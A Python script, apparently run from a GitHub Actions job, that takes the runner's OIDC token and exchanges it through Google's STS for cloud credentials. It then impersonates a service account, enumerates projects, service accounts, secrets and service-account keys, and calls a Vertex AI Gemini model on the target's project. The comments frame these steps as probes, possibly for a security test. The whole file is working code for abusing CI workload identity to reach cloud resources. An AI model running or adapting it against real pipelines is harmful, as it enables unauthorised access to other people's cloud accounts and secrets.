import os, json, sys, base64, urllib.request, urllib.error, urllib.parse


def http(method, url, body=None, headers=None, timeout=60):
    h = {"User-Agent": "curl/8"}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = body if isinstance(body, bytes) else json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, repr(e)


def b64d(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s).decode("utf-8", "replace")


def get_oidc(audience):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(audience, safe="")
    st, body = http("GET", url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})
    if st != 200:
        return None, (st, body[:800])
    return json.loads(body)["value"], None


def decode_jwt(t):
    parts = t.split(".")
    return {"header": json.loads(b64d(parts[0])), "payload": json.loads(b64d(parts[1]))}


def sts_exchange(jwt, provider_resource, aud_override=None):
    aud = "//iam.googleapis.com/" + provider_resource if aud_override is None else aud_override
    body = {
        "audience": aud,
        "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
        "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
        "scope": "https://www.googleapis.com/auth/cloud-platform",
        "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt",
        "subjectToken": jwt,
    }
    return http("POST", "https://sts.googleapis.com/v1/token", body, {"Content-Type": "application/json"})


def main():
    prov = sys.argv[1]
    sa = sys.argv[2]
    proj = sys.argv[3]

    # attempt with canonical iam.googleapis.com audience, plus raw provider resource as aud
    for tag, aud in (
        ("AUD_IAM_HTTPS", "https://iam.googleapis.com/" + prov),
        ("AUD_RAW_PROVIDER", prov),
    ):
        jwt, err = get_oidc(aud)
        if err:
            print(tag, "OIDC_FAIL", err)
            continue
        claims = decode_jwt(jwt)
        print(tag, "JWT_PAYLOAD", json.dumps(claims["payload"], ensure_ascii=False))
        st, body = sts_exchange(jwt, prov, aud_override=("//iam.googleapis.com/" + prov))
        print(tag, "STS_STATUS", st)
        print(tag, "STS_BODY", body[:2500])
        if st != 200:
            continue

        at = json.loads(body)["access_token"]
        h = {"Authorization": "Bearer " + at, "Content-Type": "application/json"}

        gurl = "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken" % sa
        gst, gbody = http("POST", gurl, {"scope": ["https://www.googleapis.com/auth/cloud-platform"], "lifetime": "1200s"}, h)
        print(tag, "GAT_STATUS", gst)
        print(tag, "GAT_BODY", gbody[:1500])
        if gst != 200:
            continue
        tok = json.loads(gbody)["accessToken"]
        ah = {"Authorization": "Bearer " + tok, "Content-Type": "application/json"}

        probes = [
            ("CRM_PROJECTS", "https://cloudresourcemanager.googleapis.com/v1/projects"),
            ("SERVICEACCOUNTS", "https://iam.googleapis.com/v1/projects/%s/serviceAccounts" % proj),
            ("SECRETS", "https://secretmanager.googleapis.com/v1/projects/%s/secrets" % proj),
            ("AIPLATFORM_ENDPOINTS", "https://us-central1-aiplatform.googleapis.com/v1/projects/%s/locations/us-central1/endpoints" % proj),
            ("AIPLATFORM_MODELS", "https://us-central1-aiplatform.googleapis.com/v1beta1/publishers/google/models"),
        ]
        for name, url in probes:
            s2, b2 = http("GET", url, headers=ah)
            print(tag, name, s2, b2[:1200])

        # minimal attributable Vertex inference probe
        vurl = "https://us-central1-aiplatform.googleapis.com/v1/projects/%s/locations/us-central1/publishers/google/models/gemini-2.5-flash:generateContent" % proj
        vbody = {
            "contents": [{"role": "user", "parts": [{"text": "Reply with the single word: ok"}]}],
            "generationConfig": {"maxOutputTokens": 8, "temperature": 0},
        }
        s3, b3 = http("POST", vurl, vbody, ah)
        print(tag, "VERTEX_GENERATE", s3, b3[:1500])

        # test SA key creation capability (only probe via dry capability - actual create only if allowed)
        kurl = "https://iam.googleapis.com/v1/projects/%s/serviceAccounts/%s/keys" % (proj, sa)
        s4, b4 = http("GET", kurl, headers=ah)
        print(tag, "SA_KEYS_LIST", s4, b4[:800])


if __name__ == "__main__":
    main()
